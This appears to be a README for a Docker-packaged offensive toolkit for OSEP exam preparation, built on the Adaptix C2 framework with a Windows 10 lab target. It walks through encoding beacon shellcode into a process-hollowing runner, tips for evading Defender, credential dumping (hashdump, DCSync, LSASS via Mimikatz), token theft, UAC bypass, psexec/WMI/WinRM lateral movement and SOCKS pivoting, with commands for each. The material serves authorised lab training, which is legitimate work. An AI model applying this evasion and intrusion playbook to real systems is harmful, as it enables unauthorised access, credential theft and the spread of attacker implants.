# OSEP Toolkit — Adaptix in Docker

One page. Everything you need to go from zero to a working C2 with
tested payloads, aimed at OSEP.

**Goal:** pass OSEP. **Method:** Adaptix C2 for callbacks, one VMware
Win10 box as the target, test each payload before exam day.

> Only use this on systems you own or have written authorisation to
> test. OSEP labs and your own VMs qualify. Nothing else does.

---

## Contents

1. [What you need](#1-what-you-need)
2. [Lab setup — Kali + Windows 10 in VMware](#2-lab-setup)
3. [Build and start Adaptix (4 commands)](#3-build-and-start-adaptix)
4. [First beacon — prove the loop works](#4-first-beacon)
5. [How to do each task in Adaptix](#5-how-to-do-each-task-in-adaptix)
6. [Tunneling (Adaptix native vs Ligolo)](#6-tunneling)
7. [Testing every payload — see `tests/PAYLOAD_TESTS.md`](#7-testing-payloads)
8. [When something breaks](#8-when-something-breaks)

---

## 1. What you need

**Host machine (your laptop/workstation):**

- 16 GB RAM minimum (8 for the VM, 8 for everything else)
- 60 GB free disk
- VMware Workstation Pro (Windows/Linux) or VMware Fusion (macOS) — the
  free Player works too, just fewer snapshot features
- Docker + Compose v2 on the host OS, OR run Docker inside the Kali VM

**Two VMs:**

- **Kali Linux** — runs Adaptix server + client
- **Windows 10** — your target (you said you have the ISO)

---

## 2. Lab setup

### 2.1 VMware network — do this first

The single most common reason beacons don't call back is networking.
Set this up properly once and forget about it.

In **VMware → Edit → Virtual Network Editor** (Windows) or
**VMware Fusion → Settings → Network** (macOS):

1. Use **VMnet8 (NAT)** or create a new custom network — call it
   `OSEP-LAB`.
2. Subnet: `192.168.56.0/24` (or whatever you prefer — just pick one
   and stick to it)
3. Disable DHCP, or set a small DHCP range so you can assign static
   IPs to both VMs.
4. **Both VMs go on the same VMnet**. This is non-negotiable — if Kali
   is on NAT and Windows is on Bridged, callbacks won't cross.

### 2.2 Install Kali

- Minimal install is fine
- Assign it `192.168.56.10` (static)
- `sudo apt update && sudo apt install -y docker.io docker-compose-plugin git`
- `sudo usermod -aG docker $USER && newgrp docker`

### 2.3 Install Windows 10

Install from your ISO. Settings to change afterwards:

- Assign `192.168.56.20` (static)
- **Keep Defender ON** — you want to test against real AV
- **Turn OFF "Automatic sample submission"** (Windows Security →
  Virus & threat protection → Manage settings → toggle off).
  Without this, every binary you test gets uploaded to Microsoft and
  burned within hours. Your OSEP payloads get burned with it.
- Install VMware Tools (Player menu → Install VMware Tools)
- Take a snapshot named `clean-defender-on` — you'll revert to this
  between payload tests

### 2.4 Verify the two VMs can talk

From Kali:
```bash
ping -c 3 192.168.56.20   # should get replies from Windows
```

From Windows (Admin PowerShell — the built-in firewall blocks ICMP by
default; allow it just for testing):
```powershell
New-NetFirewallRule -DisplayName "Allow ICMP" -Protocol ICMPv4 -Action Allow
```
Then from Windows CMD:
```cmd
ping 192.168.56.10
```

Both directions reply = you're done with network setup.

### 2.5 File transfer between VMs

You'll need to move compiled payloads from Kali to Windows for each
test. Pick **one** method and use it consistently:

**Option A — Python HTTP server (simplest).** On Kali:
```bash
cd ~/AA-osep_toolkit_docker/docker/payload-output
python3 -m http.server 8080
```
On Windows, open Edge to `http://192.168.56.10:8080/` → download.

**Option B — SMB.** On Kali:
```bash
impacket-smbserver share ~/AA-osep_toolkit_docker/docker/payload-output -smb2support
```
On Windows: `\\192.168.56.10\share\yourfile.exe` in Explorer.

**Option C — VMware shared folders.** Works but is flakier and
sometimes writes with weird permissions. Skip unless A and B don't
work for you.

---

## 3. Build and start Adaptix

On Kali, with the toolkit unzipped:

```bash
cd AA-osep_toolkit_docker/docker

# 1. Build everything (server, extenders, Qt client, BOFs, payload builder)
./scripts/build-all.sh                    # ~20 min first time, cached after

# 2. Start the team server (leave this terminal open)
./scripts/start-server.sh

# 3. In a second terminal — launch the GUI client
./scripts/start-client.sh

# 4. Connect from the client:
#    Host: 127.0.0.1   Port: 4321   Endpoint: /endpoint
#    Password: OSEP_Docker_2026!  (edit profile.yaml if you want to change it)
#    Username: anything   Project: OSEP_Lab
```

If `build-all.sh` fails, see [section 8](#8-when-something-breaks).

---

## 4. First beacon

Prove the loop works before anything else. This is the entire C2 cycle
in miniature — if this works, the toolkit works.

### 4.1 Create an HTTP listener

In the client GUI:

1. **Listeners** tab → right-click → **Create**
2. Type: `BeaconHTTP`, Name: `http-80`
3. **Callback hosts**: `192.168.56.10` ← **your Kali IP, from the Windows view**
4. **Callback port**: `80`
5. URI: `/api/update`
6. User-Agent: `Mozilla/5.0 (Windows NT 10.0; Win64; x64)`
7. Save.

Test it from Kali first: `curl -v http://192.168.56.10:80/anything`
→ HTTP 404 = listener up.

### 4.2 Generate a shellcode agent

1. **Agents** tab → right-click → **Generate**
2. Agent: `beacon`, Listener: `http-80`, Arch: `x64`, Format:
   **Shellcode** (critical — not EXE)
3. Sleep `5`, Jitter `30`
4. Save as `agent.bin`
5. Move it to `docker/payload-input/agent.bin`

### 4.3 Encode + compile a runner

```bash
cd docker
./scripts/payload-shell.sh
```

Inside the container:
```bash
# XOR-encode the shellcode
encode-shellcode xor /input/agent.bin 0xfa
# Output: big C# byte array — scroll up and copy it all

# Open the runner in vim, replace the `encryptedBuf` array with the output
vim /payloads/shellcode_runners/04_process_hollowing.cs

# Compile
compile-cs /payloads/shellcode_runners/04_process_hollowing.cs
# → /output/04_process_hollowing.exe appears
```

### 4.4 Fire it

Transfer `04_process_hollowing.exe` to Windows using one of the
methods in §2.5. Double-click it.

In the Adaptix client → **Sessions** tab: a new row appears within
the jitter window (≤ ~7 seconds). Double-click → interactive console.

Run `whoami`, `hostname`, `pwd`. If those return real values, you're
done with setup.

---

## 5. How to do each task in Adaptix

Quick lookup — what you want to do, how to do it. Detailed notes are
in the Adaptix GitBook; this is the short version.

### 5.1 Basic interaction

In the agent console:

| Goal                          | Command                              |
| ----------------------------- | ------------------------------------ |
| Run a cmd                     | `shell whoami /all`                  |
| Run PowerShell                | `powershell Get-Process`             |
| Run .NET assembly in memory   | `execute-assembly /path/to/tool.exe` |
| List files                    | `ls C:\Users\`                       |
| Change dir                    | `cd C:\Users\victim`                 |
| Download file from target     | `download C:\loot\file.docx`         |
| Upload file to target         | `upload /local/file.exe`             |
| Current privileges            | `shell whoami /priv`                 |
| Adjust sleep                  | `sleep 10 30` (10s, 30% jitter)      |
| Interactive mode (for tunnels)| `sleep 0` — beacon becomes realtime  |
| Kill the beacon               | `exit`                               |

### 5.2 Privilege escalation

```
whoami /priv                  # what do I have?
getsystem                     # try to elevate to SYSTEM (needs admin)
steal_token <pid>             # steal token from another process
rev2self                      # drop the stolen token
```

For UAC bypasses without `getsystem` working, load the Extension-Kit
(next section) and use its `elevate` BOF set.

### 5.3 Loading Extension-Kit (BOFs)

Without this, you have ~20 built-in commands. With it, you have
Mimikatz, LDAP enum, DCSync, injection primitives, etc.

1. Client → **Main menu → AxScript → Script Manager**
2. Right-click → **Load New**
3. Navigate to `docker/ext-kit-dist/extension-kit.axs` on the Kali host
4. Load it

New commands immediately available in every agent console:

| Category       | Commands                                                      |
| -------------- | ------------------------------------------------------------- |
| Credentials    | `hashdump`, `logonpasswords`, `dcsync <domain> <user>`        |
| Discovery     | `ldapsearch <filter>`, `netview`, `userenum`, `nbtscan`       |
| Injection      | `inject <pid> <shellcode>`                                    |
| Elevation      | `elevate` (family of UAC bypasses)                            |
| Lateral        | `runas-user`, BOF-based psexec/wmi/winrm                      |

To make this auto-load at server startup, uncomment the `axscripts:`
line in `docker/profile.yaml` and restart:
```bash
docker compose --profile runtime restart
```

### 5.4 Lateral movement (native Adaptix)

All require valid creds or a stolen token first.

```
jump psexec   <target_host> <listener>
jump wmi      <target_host> <listener>
jump winrm    <target_host> <listener>
jump ssh      <target_host> <listener> <user> <password>
```

To link a child beacon back through the parent (no direct internet
for the child target):
```
link smb \\target\pipe\<pipename>    # SMB-pipe pivot
link tcp <target>:<port>             # TCP pivot
```

### 5.5 Credential dumping

Use the BOF whenever possible — no process drop, no disk write.

```
logonpasswords          # BOF — sekurlsa::logonpasswords
hashdump                # BOF — SAM hashes (requires SYSTEM)
dcsync corp.local DA    # BOF — DCSync corp.local\DA
```

If the BOF fails (very patched host, Defender on LSASS), fall back to
`payloads/ad_tools/ps_mimikatz_lsass.ps1` via
`powershell-import` then `powershell`.

### 5.6 File + process browsers (GUI)

Adaptix has GUI browsers — much faster than typing `ls` repeatedly:

- Session row → **Open** → **File browser** → browse, right-click
  download
- Session row → **Open** → **Process browser** → right-click PID →
  steal token / kill / inject

---

## 6. Tunneling

### 6.1 Adaptix native vs Ligolo-ng — short answer

**For OSEP: use Adaptix native. Don't upload Ligolo.** Fewer moving
parts, less AV surface, one less binary to explain in your report.

Comparison:

| Feature                | Adaptix native        | Ligolo-ng                  |
| ---------------------- | --------------------- | -------------------------- |
| SOCKS4 / SOCKS5        | ✅ (reworked 2025, RFC-compliant) | ❌ (uses TUN instead) |
| SOCKS5 with IPv6       | ✅                    | ✅                         |
| Local port forward     | ✅                    | ✅                         |
| Reverse port forward   | ✅                    | ✅                         |
| Port scan through it   | ✅ (works with nmap via proxychains) | ✅ (native TCP + UDP) |
| Extra binary on target | ❌ — uses existing beacon | ✅ — agent.exe needed  |
| AV detection surface   | Whatever your beacon is | Beacon + Ligolo agent   |
| UDP scanning           | ❌ (SOCKS is TCP)     | ✅                         |
| ICMP through tunnel    | ❌                    | ✅                         |
| Setup commands         | 2                     | 5+ (agent + interface)     |

For OSEP labs and exam, the things Ligolo does that Adaptix doesn't
(UDP + ICMP through the tunnel) basically don't come up. TCP via
SOCKS5 through the beacon covers everything the exam tests.

### 6.2 Adaptix SOCKS setup — the 3-command version

In the beacon console:
```
sleep 0                  # put beacon in interactive mode (required)
socks start 1080         # start a SOCKS5 listener on Kali:1080
```

On Kali:
```bash
# Edit /etc/proxychains4.conf — at the bottom, replace any "socks4/5" line with:
echo "socks5 127.0.0.1 1080" | sudo tee -a /etc/proxychains4.conf

# Use it with any TCP tool:
proxychains nmap -sT -Pn -p 445,3389 192.168.10.5
proxychains crackmapexec smb 192.168.10.0/24
proxychains rdesktop 192.168.10.5
proxychains impacket-secretsdump corp/admin:pass@192.168.10.5
```

Stop it when done:
```
socks stop
sleep 5 30               # back to normal callback interval
```

### 6.3 Local port forward

You want to hit an internal RDP on 192.168.10.5:3389 directly from
Kali, as if it were local.

```
portfwd add 13389 192.168.10.5 3389
```

Then on Kali:
```bash
rdesktop 127.0.0.1:13389
# or: xfreerdp /u:user /p:pass /v:127.0.0.1:13389
```

Remove it:
```
portfwd del 13389
```

### 6.4 Reverse port forward

You have a tool on Kali (e.g. `impacket-smbserver`) that the target
needs to reach — but the target can't route to Kali directly, only to
the compromised host that owns the beacon.

```
# Listen on beacon host port 8445, forward to Kali:445
portfwd add -R 8445 192.168.56.10 445
```

Target now hits `\\<beacon-host>:8445\share\` and traffic tunnels
back to your SMB server on Kali.

---

## 7. Testing payloads

Don't trust any payload until you've tested it yourself on the Windows
VM with Defender on. The specific test procedure for each runner,
bypass, and macro is in:

**→ `tests/PAYLOAD_TESTS.md`** ← that's the testing guide

It covers every file in `payloads/`, one at a time, with:

- What it does
- How to prep it (shellcode, keys, etc.)
- Exactly what to run on the target
- What "success" looks like
- What to do if it gets caught
- OSEP relevance

Workflow:
1. Revert Win10 VM to the `clean-defender-on` snapshot
2. Pick next payload from the test matrix
3. Follow its test procedure
4. Mark result (pass / fail / caught) in the matrix
5. Revert snapshot, repeat

### Realistic expectations

Some of these payloads will get caught by an up-to-date Defender.
That's expected and OSEP-relevant — the exam grades you on knowing
**when to use which technique**, not on having one magic runner that
beats everything.

- **Plain-text runners (`01_basic_runner.cs`)** — will be caught.
  Included for teaching.
- **XOR runners with the default key `0xfa`** — may be caught. The
  key `0xfa` appears in public examples on the internet, so
  signature-ish heuristics fingerprint it. **Change the key** (any
  value 0x01–0xff except 0x00).
- **AES runners with the default password** — same problem. The
  literal string `OSEPPassword2024!` is probably in someone's training
  data by now. **Change it** to something random per test.
- **Process hollowing + AES + random keys** — currently works against
  Defender with sample submission off (as of this writing). Sample
  submission ON will burn your binary within ~30 min.

See `tests/PAYLOAD_TESTS.md` for how to generate fresh keys per test.

---

## 8. When something breaks

Group symptoms by phase:

### Build fails

| Symptom                                | Fix                                                                          |
| -------------------------------------- | ---------------------------------------------------------------------------- |
| `docker: command not found`            | `curl -fsSL https://get.docker.com \| sudo sh && sudo usermod -aG docker $USER && newgrp docker` |
| `permission denied ... /var/run/docker.sock` | `newgrp docker` or log out/in                                           |
| `docker compose: unknown command`      | Install compose v2: `sudo apt install docker-compose-plugin`                 |
| `make: No rule to make target 'server'`| Adaptix upstream changed. Edit `docker/.env` → set `ADAPTIX_REF=<older-tag>` |
| `dist/adaptixserver missing` after build | Disk full or build crashed silently. `df -h`, then `docker compose --profile build-server-ext up --build` with eyes on output |
| Extension-Kit fails on nanodump        | Known ARM64 issue; other BOFs still build. Ignore the one failure           |

### Server won't start

| Symptom                        | Fix                                                    |
| ------------------------------ | ------------------------------------------------------ |
| `bind: address already in use` | Something else owns :4321. `sudo ss -ltnp sport = :4321` to find it, or change port in `profile.yaml` |
| `failed to load extender`      | Runtime image didn't get the `.so` files. Rebuild: `docker compose --profile build-server-ext build --no-cache` |
| `unable to load certificate`   | `rm docker/data/server.rsa.* && ./scripts/start-server.sh` (entrypoint regenerates) |

### Client won't connect

| Symptom                  | Fix                                                          |
| ------------------------ | ------------------------------------------------------------ |
| `TLS handshake timeout`  | Use `127.0.0.1` not `localhost`. Check firewall: `sudo ufw allow 4321/tcp` |
| Password rejected        | Compare exactly against `docker/profile.yaml` — trailing whitespace matters |
| Listeners tab empty after connect | Server started without extenders. See "failed to load extender" above |

### Beacon doesn't call back

Ladder — cheapest checks first:

1. **From target, can you reach the listener?**
   PowerShell: `iwr http://192.168.56.10:80/anything`
   Any response (even 404) = network OK.
2. **Does the runner crash on launch?** Run it in a cmd window — our
   runners print status. No output at all = Defender ate it before
   `main` ran.
3. **Defender catching it?** Temporarily exclude a folder (Windows
   Security → Exclusions) and run it from there. If it works
   excluded but not outside, that's AV. Change your keys / use AES /
   use hollowing.
4. **Arch mismatch?** Adaptix Generate: Architecture = x64. `compile-cs`
   is hardcoded to x64. Target process (svchost etc.) is 64-bit. Any
   mismatch silently crashes.
5. **AES decrypt fails?** Cryptographic exception = your `aesPassword`
   / `aesSalt` / `aesIV` in the runner don't match encoder output. Copy
   carefully, all four values.

### Beacon calls back once then dies

```
sleep 5 30     # reset from any extreme sleep setting
```
Or the target process it injected into was killed — process hollowing
into svchost survives that, plain injection into e.g. notepad doesn't.

### Nuke and start over

```bash
cd docker/
./scripts/clean.sh all       # type YES
./scripts/build-all.sh
```
# OSEP-C2
